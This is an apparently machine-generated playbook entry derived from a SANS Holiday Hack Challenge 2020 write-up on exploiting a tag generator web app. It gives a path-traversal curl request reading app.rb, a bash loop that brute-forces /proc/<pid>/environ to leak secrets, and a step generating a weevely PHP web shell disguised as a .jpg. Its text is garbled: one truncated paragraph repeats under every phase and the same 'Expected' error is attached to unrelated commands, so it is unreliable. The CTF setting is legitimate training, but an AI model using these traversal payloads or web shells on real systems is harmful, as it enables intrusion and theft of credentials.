# Objective 8 – Broken Tag Generator

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-02781CB7038A306E`
> Repository: beta-j/SANS-Holiday-Hack-Challenge-2020
> Original path: OBJECTIVE 08 - Broken Tag Generator.md
> Source: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2020/blob/852cc6862fa2ff05ca75b8c80d0c1854915eb7a1/OBJECTIVE%2008%20-%20Broken%20Tag%20Generator.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** SANS Holiday Hack Challenge 2020
**Difficulty:** 

## Description

Help Noel Boetie fix the Tag Generator in the Wrapping Room. What value is in the environment variable GREETZ? Talk to Holly Evergreen in the kitchen for help with this.

## Concept

Help Noel Boetie fix the Tag Generator in the Wrapping Room. What value is in the environment variable GREETZ? Talk to Holly Evergreen in the kitchen for help with this.

## Objective

Reproduce the documented solution for Objective 8 – Broken Tag Generator and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PROCEDURE:
- PROCEDURE: (command 2)
- PROCEDURE: (command 3)
- Note

## Tools

curl, file

## Phases

### analysis: PROCEDURE:

Holly Evergreen and Noel Boetie both seem to think the problem is related to the file upload feature of the tag generator – so let’s start by looking at that. If we upload an image and look at the network events in the Firefox console, we see that the image file is renamed and is stored at a URI that looks similar to https://tag-generator.kringlecastle.com/image?id=f3870e1f-7f10-49c1-a84f-1a11c7ed71b1.jpg This looks like it might be vulnerable to LFI? Sure enough – it is! I try # curl https://ta

```bash
curl https://tag-generator.kringlecastle.com/image?id=../../../../../../../../app/lib/app.rb
```

**Expected:** Error in /app/lib/app.rb: Unsupported file type: /tmp/RackMultipart20201231-1-1m1x12e.php

### analysis: PROCEDURE: (command 2)

Holly Evergreen and Noel Boetie both seem to think the problem is related to the file upload feature of the tag generator – so let’s start by looking at that. If we upload an image and look at the network events in the Firefox console, we see that the image file is renamed and is stored at a URI that looks similar to https://tag-generator.kringlecastle.com/image?id=f3870e1f-7f10-49c1-a84f-1a11c7ed71b1.jpg This looks like it might be vulnerable to LFI? Sure enough – it is! I try # curl https://ta

```bash
#!/bin/bash
for ((i=0; i<=32768; i++))
do
  echo $i
  curl https://tag-generator.kringlecastle.com/image?id=../../../../proc/$i/environ
done
```

**Expected:** Error in /app/lib/app.rb: Unsupported file type: /tmp/RackMultipart20201231-1-1m1x12e.php

### analysis: PROCEDURE: (command 3)

Holly Evergreen and Noel Boetie both seem to think the problem is related to the file upload feature of the tag generator – so let’s start by looking at that. If we upload an image and look at the network events in the Firefox console, we see that the image file is renamed and is stored at a URI that looks similar to https://tag-generator.kringlecastle.com/image?id=f3870e1f-7f10-49c1-a84f-1a11c7ed71b1.jpg This looks like it might be vulnerable to LFI? Sure enough – it is! I try # curl https://ta

```bash
./tagscript.sh >> tagoutput.txt
```

**Expected:** Error in /app/lib/app.rb: Unsupported file type: /tmp/RackMultipart20201231-1-1m1x12e.php

### analysis: Note

I have a hunch that this webapp can also be compromised by remote code execution (RCE). So I create a payload in weevely ending with a .jpg extension: Now I should be able to find uploadmeplease.jpg in the /tmp/ directory. And sure enough, running curl https://tag-generator.kringlecastle.com/image?id=../tmp/uploadmeplease.jpg shows me the php script – muahahaha. Although I thought it would be plain sailing from here on out, unfortunately I got stuck – although curl requests show me the contents

**Expected:** $ weevely generate pwnage /root/uploadmeplease.jpg

## Source

- Repository: `beta-j/SANS-Holiday-Hack-Challenge-2020`
- Path: `OBJECTIVE 08 - Broken Tag Generator.md`
- Commit: `852cc6862fa2ff05ca75b8c80d0c1854915eb7a1`
- URL: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2020/blob/852cc6862fa2ff05ca75b8c80d0c1854915eb7a1/OBJECTIVE%2008%20-%20Broken%20Tag%20Generator.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
